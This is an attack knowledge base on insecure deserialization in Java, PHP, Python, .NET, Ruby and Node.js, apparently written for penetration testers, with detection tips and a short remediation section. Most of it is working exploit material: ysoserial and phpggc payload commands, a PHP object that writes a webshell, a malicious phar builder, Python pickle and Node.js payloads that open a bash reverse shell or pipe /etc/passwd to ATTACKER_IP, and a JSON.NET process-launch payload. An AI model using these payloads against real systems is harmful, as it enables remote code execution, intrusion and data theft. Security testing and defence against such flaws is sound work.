# Insecure Deserialization Attack Knowledge Base

## Overview

Insecure deserialization occurs when applications deserialize (convert serialized data back to objects) untrusted data without proper validation. Attackers can manipulate serialized objects to achieve remote code execution, authentication bypass, denial of service, or arbitrary file access.

- **OWASP Classification**: A08:2021 - Software and Data Integrity Failures
- **Common Targets**: Java applications (RMI, JMX, JMS), PHP applications, Python pickle usage, .NET ViewState, Ruby Marshal, Node.js
- **Severity**: Critical (CVSS 9.8 for RCE)
- **Impact**: Remote code execution, authentication bypass, privilege escalation, denial of service

## Detection Methods

### Identifying Serialization Usage

1. **Java**: Look for `rO0AB` (base64) or `AC ED 00 05` (hex) in cookies, parameters, or traffic
2. **PHP**: Look for `O:` followed by class name and properties (e.g., `O:4:"User":2:{...}`)
3. **Python pickle**: Look for `\x80` prefix or `gASV` (base64) in data
4. **.NET**: Look for `AAEAAAD` (base64) or ViewState parameters, JSON with `$type` fields
5. **Ruby Marshal**: Look for `\x04\x08` prefix
6. **Node.js**: Look for `_$$ND_FUNC$$_` patterns or JSON with type hints

### Common Locations

- Cookies (session data, remember-me tokens)
- Hidden form fields (ViewState in .NET)
- API request/response bodies
- Message queues (JMS, RabbitMQ)
- Cache stores (Redis, Memcached)
- File uploads
- Custom protocol traffic

### Automated Detection

```bash
# ysoserial - generate Java deserialization payloads
java -jar ysoserial.jar CommonsCollections1 "whoami" | base64

# GadgetProbe - identify available gadget chains
java -jar GadgetProbe.jar -t http://target.com -w wordlist.txt

# Nuclei deserialization templates
nuclei -u "http://target.com" -tags deserialization -silent

# Burp Suite extensions
# Java Deserialization Scanner
# Freddy (Deserialization Bug Finder)
# Java Serial Killer
```

### Manual Detection

```python
import requests
import base64

# Test for Java deserialization
# AC ED 00 05 is the Java serialization magic bytes
java_magic = base64.b64encode(b'\xac\xed\x00\x05').decode()

# Send to suspected endpoints
headers = {'Content-Type': 'application/x-java-serialized-object'}
resp = requests.post(target_url, data=base64.b64decode(java_magic), headers=headers)
# Look for ClassNotFoundException or similar Java errors in response
```

### Judgment Criteria

- Serialized data format detected in parameters, cookies, or traffic
- Application error messages reveal deserialization framework
- Server-side exceptions when sending malformed serialized data
- Response time changes with time-delay payloads
- DNS/HTTP callbacks received after sending gadget chain payloads

## Exploitation Techniques

### Java Deserialization

```bash
# Identify Java serialized data
# Base64: starts with rO0AB
# Raw hex: AC ED 00 05

# ysoserial - comprehensive gadget chain tool
# Generate payloads for different library versions

# CommonsCollections1 (Apache Commons Collections 3.x)
java -jar ysoserial.jar CommonsCollections1 "curl http://ATTACKER_IP/callback" > payload.bin

# CommonsCollections5 (Apache Commons Collections 3.x, no InvokerTransformer)
java -jar ysoserial.jar CommonsCollections5 "curl http://ATTACKER_IP/callback" > payload.bin

# CommonsCollections6 (Apache Commons Collections 3.x + 4.x)
java -jar ysoserial.jar CommonsCollections6 "whoami" > payload.bin

# CommonsCollections7
java -jar ysoserial.jar CommonsCollections7 "id" > payload.bin

# CommonsBeanutils1 (Apache Commons Beanutils)
java -jar ysoserial.jar CommonsBeanutils1 "id" > payload.bin

# Spring (Spring Framework)
java -jar ysoserial.jar Spring1 "id" > payload.bin

# Hibernate1 (Hibernate ORM)
java -jar ysoserial.jar Hibernate1 "id" > payload.bin

# Groovy1
java -jar ysoserial.jar Groovy1 "id" > payload.bin

# BeanShell1 (BeanShell scripting)
java -jar ysoserial.jar BeanShell1 "id" > payload.bin

# JRMPClient (trigger outbound connection)
java -jar ysoserial.jar JRMPClient "ATTACKER_IP:1099" > payload.bin

# URLDNS (DNS callback only, no code execution - safe probe)
java -jar ysoserial.jar URLDNS "http://CALLBACK.attacker.com" > dns_probe.bin

# Base64 encode for HTTP transmission
java -jar ysoserial.jar CommonsCollections6 "id" | base64 -w0

# Send via curl
PAYLOAD=$(java -jar ysoserial.jar CommonsCollections6 "id" | base64 -w0)
curl -X POST "http://target.com/api" -H "Content-Type: application/x-java-serialized-object" --data-binary @payload.bin

# Via cookie
curl "http://target.com/" -H "Cookie: session=$PAYLOAD"
```

### Java - Specific Framework Attacks

```bash
# Apache Shiro (rememberMe cookie)
# Default key: kPH+bIxk5D2deZiIxcaaaA==
# Generate payload encrypted with default key
python3 shiro_exploit.py -t http://target.com -k kPH+bIxk5D2deZiIxcaaaA== -g CommonsCollections2 -c "id"

# Jenkins (Java serialized objects via CLI)
python3 jenkins_exploit.py http://target.com:8080/ "whoami"

# WebLogic (T3 protocol deserialization)
python3 weblogic_exploit.py -t target.com -p 7001 -c "id"

# JBoss (JMX/RMI deserialization)
# Access via /invoker/JMXInvokerServlet
curl "http://target.com/invoker/JMXInvokerServlet" --data-binary @payload.bin

# Spring Boot Actuator (H2 console, env endpoint)
curl http://target.com/actuator
curl http://target.com/actuator/env

# Apache Tomcat (AJP Ghostcat - CVE-2020-1938)
# If AJP port 8009 is exposed
python3 ajpShooter.py http://target.com 8009 /WEB-INF/web.xml read
```

### PHP Deserialization

```php
# PHP serialized format
# O:4:"User":2:{s:4:"name";s:5:"admin";s:4:"role";s:5:"admin";}
# O:<class_name_length>:"<class_name>":<property_count>:{<properties>}

# Magic methods exploited in PHP deserialization:
# __wakeup()   - called on unserialize()
# __destruct() - called when object is destroyed
# __toString() - called when object is used as string
# __call()     - called on undefined method
# __get()      - called on undefined property access
# __set()      - called on undefined property write
```

```php
# Example: Payload to write webshell via exploitable class
# If a class writes content on destruct:
# class Logger {
#   public $file;
#   public $data;
#   public function __destruct() { file_put_contents($this->file, $this->data); }
# }

O:6:"Logger":2:{s:4:"file";s:25:"/var/www/html/shell.php";s:4:"data";s:34:"<?php system($_GET['c']); ?>";}

# Example: File deletion payload
# class FileHandler { public $filename; public function __destruct() { unlink($this->filename); } }
O:11:"FileHandler":1:{s:8:"filename";s:11:"/etc/passwd";}
```

```bash
# PHPGGC - PHP Generic Gadget Chains
# List available gadget chains
phpggc -l

# Generate payload
phpggc Laravel/RCE1 system "id" -b      # base64 encoded
phpggc Symfony/RCE1 system "id"
phpggc Magento/SQLI "select version()"
phpggc WordPress/RCE1 system "id"
phpggc Guzzle/RCE1 system "id"
phpggc Monolog/RCE1 system "id"
phpggc Doctrine/RCE1 system "id"
phpggc SlimPHP/RCE1 system "id"
phpggc CakePHP/RCE1 system "id"

# Common PHP frameworks with known chains:
# Laravel, Symfony, WordPress, Magento, CakePHP, Yii, Slim
# Monolog, Guzzle, Doctrine, SwiftMailer

# Phar deserialization (trigger unserialize via file operations)
# If application uses file_exists(), is_dir(), file_get_contents() on user input
# Upload a .phar file and reference it:
# phar://uploads/evil.phar/test.txt
# The __destruct of any class in the phar metadata is called

# Generate malicious phar file
php -r '
$phar = new Phar("evil.phar");
$phar->startBuffering();
$phar->setStub("<?php __HALT_COMPILER(); ?>");
$o = new Logger();
$o->file = "/var/www/html/shell.php";
$o->data = "<?php system(\$_GET[\"c\"]); ?>";
$phar->setMetadata($o);
$phar->addFromString("test.txt", "test");
$phar->stopBuffering();
'
```

### Python Pickle Deserialization

```python
# Python pickle is inherently unsafe - any unpickling of untrusted data is exploitable

# Basic RCE payload
import pickle
import base64
import os

class Exploit:
    def __reduce__(self):
        return (os.system, ('id',))

payload = base64.b64encode(pickle.dumps(Exploit()))
print(payload.decode())

# Reverse shell payload
class ReverseShell:
    def __reduce__(self):
        import os
        return (os.system, ('bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1',))

payload = base64.b64encode(pickle.dumps(ReverseShell()))
print(payload.decode())

# Using subprocess for output capture
class Exploit:
    def __reduce__(self):
        import subprocess
        return (subprocess.check_output, (['id'],))

# Out-of-band data exfiltration
class Exploit:
    def __reduce__(self):
        import os
        return (os.system, ('curl http://ATTACKER_IP/$(whoami)',))

# Multi-command execution
class Exploit:
    def __reduce__(self):
        import os
        return (os.system, ('id; cat /etc/passwd | curl -X POST -d @- http://ATTACKER_IP/',))
```

```bash
# fickling - analyze and create pickle exploits
fickling --check suspicious.pkl
fickling --inject "os.system('id')" clean.pkl -o evil.pkl

# Common Python frameworks using pickle:
# Django (session serialization with PickleSerializer)
# Flask (if configured with pickle sessions)
# Celery (task serialization)
# Redis/Memcached (cached objects)
# ML/AI applications (model files - .pkl, .pickle)
# PyYAML (yaml.load with FullLoader vulnerability)
```

### .NET Deserialization

```bash
# Identify .NET serialized data
# ViewState: base64 data in __VIEWSTATE parameter
# BinaryFormatter: AAEAAAD prefix (base64)
# SoapFormatter: XML with SOAP namespace
# ObjectStateFormatter: used in ViewState

# ysoserial.net - generate .NET payloads
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "whoami" -o base64
ysoserial.exe -g WindowsIdentity -f BinaryFormatter -c "calc.exe" -o base64
ysoserial.exe -g TextFormattingRunProperties -f BinaryFormatter -c "whoami" -o base64
ysoserial.exe -g PSObject -f BinaryFormatter -c "whoami" -o base64
ysoserial.exe -g ActivitySurrogateSelectorFromFile -f BinaryFormatter -c "ExploitClass.cs;System.dll" -o base64

# Available formatters:
# BinaryFormatter, SoapFormatter, LosFormatter,
# ObjectStateFormatter, NetDataContractSerializer,
# DataContractSerializer, Json.Net, JavaScriptSerializer

# ViewState deserialization (if machineKey is known)
# Common locations for machineKey: web.config, machine.config

# ViewState without MAC validation
ysoserial.exe -g TypeConfuseDelegate -f ObjectStateFormatter -c "whoami" -o base64

# With known machine key
ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "whoami" \
  --validationalg="SHA1" --validationkey="KEY" \
  --generator="GENERATOR" --viewstateuserkey="USER_KEY" \
  --isdebug --islegacy

# JSON.NET deserialization
# If TypeNameHandling is not None, inject $type
{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35","MethodName":"Start","MethodParameters":{"$type":"System.Collections.ArrayList, mscorlib, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089","$values":["cmd","/c whoami"]},"ObjectInstance":{"$type":"System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"}}
```

### Ruby Marshal Deserialization

```ruby
# Ruby Marshal format starts with \x04\x08

# Generate payload using ERB template
require 'erb'
require 'base64'

code = '<%=`id`%>'
erb = ERB.allocate
erb.instance_variable_set(:@src, code)
erb.instance_variable_set(:@filename, "exploit")

payload = Base64.encode64(Marshal.dump(erb))
puts payload

# Universal RCE gadget chain for Ruby on Rails
# Use Brakeman for static analysis of Rails apps
# Known gadget chains exist in ActiveSupport, ERB, Rack
```

### Node.js Deserialization

```javascript
// node-serialize vulnerability
// Payload format with IIFE (Immediately Invoked Function Expression):
{"rce":"_$$ND_FUNC$$_function(){require('child_process').execSync('id')}()"}

// With output capture
{"rce":"_$$ND_FUNC$$_function(){return require('child_process').execSync('id').toString()}()"}

// Reverse shell
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1')}()"}

// cryo deserialization
// funcster deserialization
// js-yaml (yaml.load with !!js/function)
```

### Common Indicators of Exploitability

1. Endpoints accepting serialized objects (binary POST data)
2. Cookies containing serialized data
3. Hidden form fields with base64-encoded data
4. Java `.readObject()` calls
5. Python `pickle.loads()` usage
6. PHP `unserialize()` calls
7. .NET `BinaryFormatter`, `ObjectStateFormatter`
8. Ruby `Marshal.load()` calls
9. Node.js `serialize.unserialize()` calls

## Verification Methods

1. **Confirm deserialization**: Verify the application processes serialized input (DNS callback with URLDNS)
2. **Confirm RCE**: Execute harmless commands (whoami, id, hostname)
3. **Use out-of-band techniques**: DNS/HTTP callbacks for blind deserialization
4. **Identify gadget chain**: Determine which library/gadget chain works
5. **Verify specific gadget chain availability**: Check library versions present
6. **Evidence collection**:
   - Serialized payload used
   - HTTP request/response showing exploitation
   - Command execution output
   - Gadget chain and library version identified

## Remediation Suggestions

### Quick Mitigations
- Do not deserialize untrusted data
- Implement integrity checks (HMAC) on serialized data
- Use allowlists for permitted classes during deserialization
- Monitor and alert on deserialization errors
- Apply available security patches for known gadget chain libraries

### Root Cause Fixes

```java
// Java - Use ObjectInputFilter (Java 9+)
ObjectInputFilter filter = ObjectInputFilter.Config.createFilter(
    "java.base/*;!*"
);
ObjectInputStream ois = new ObjectInputStream(input);
ois.setObjectInputFilter(filter);
```

```python
# Python - Never use pickle with untrusted data
# Use JSON, MessagePack, or Protocol Buffers instead
import json
data = json.loads(user_input)  # Safe
# NOT: data = pickle.loads(user_input)  # Dangerous
```

```php
// PHP - Use JSON instead of unserialize()
$data = json_decode($input, true);  // Safe
// NOT: $data = unserialize($input);  // Dangerous

// If unserialize is necessary, use allowed_classes
$data = unserialize($input, ['allowed_classes' => ['SafeClass']]);
```

```csharp
// .NET - Disable TypeNameHandling in JSON.NET
var settings = new JsonSerializerSettings {
    TypeNameHandling = TypeNameHandling.None  // Default and safe
};
```

- Replace native serialization with safe formats (JSON, XML, Protocol Buffers)
- Remove unused gadget chain libraries from classpath
- Implement runtime application self-protection (RASP)
- Use language-level deserialization filters
- Regular dependency updates to patch known gadget chains
- Implement network egress filtering to detect exploitation attempts
- Disable `TypeNameHandling` in .NET JSON serializers
- Use `look-ahead` deserialization in Java
